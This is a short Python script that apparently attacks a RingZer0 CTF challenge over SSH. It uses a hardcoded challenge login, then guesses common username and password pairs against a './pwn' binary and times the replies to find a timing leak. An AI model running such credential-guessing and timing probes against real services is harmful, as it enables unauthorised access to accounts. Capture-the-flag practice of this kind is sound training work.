#!/usr/bin/env python3
import subprocess
import time

HOST = "challenges.ringzer0ctf.com"
PORT = "10162"
USER = "pwnme"
PASS = "6Kohr84Vsa"
BASE = [
    "sshpass", "-p", PASS, "ssh",
    "-o", "StrictHostKeyChecking=no",
    "-o", "UserKnownHostsFile=/dev/null",
    "-o", "LogLevel=ERROR",
    "-p", PORT, f"{USER}@{HOST}",
    "./pwn",
]

USERNAMES = ["admin", "root", "pwnme", "user", "test", "guest", "ringzer0", "Mr.Un1k0d3r", "GuilT"]
PASSWORDS = ["admin", "root", "pwnme", "password", "Password", "123456", "6Kohr84Vsa", "guest", "test", "ringzer0", ""]

def attempt(u, p):
    payload = (u + "\n" + p + "\n").encode()
    t0 = time.perf_counter()
    proc = subprocess.Popen(BASE, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    try:
        out, err = proc.communicate(payload, timeout=4)
    except subprocess.TimeoutExpired:
        proc.kill()
        out, err = proc.communicate()
    dt = time.perf_counter() - t0
    return dt, proc.returncode, out.decode("latin-1", "replace"), err.decode("latin-1", "replace")

def main():
    for u in USERNAMES:
        row = []
        dt, rc, out, err = attempt(u, "x")
        row.append((u, dt, rc, out.replace("\n", "\\n")[:120]))
        print(f"USER {u!r}: {dt:.3f}s rc={rc} out={out.replace(chr(10),'|')[:160]}")
    print("\n[common pairs]")
    for u in USERNAMES:
        for p in PASSWORDS:
            dt, rc, out, err = attempt(u, p)
            if "Wrong username / password" not in out or dt > 1.2:
                print(f"{u!r}:{p!r} {dt:.3f}s rc={rc} out={out.replace(chr(10),'|')[:200]}")

if __name__ == "__main__":
    main()
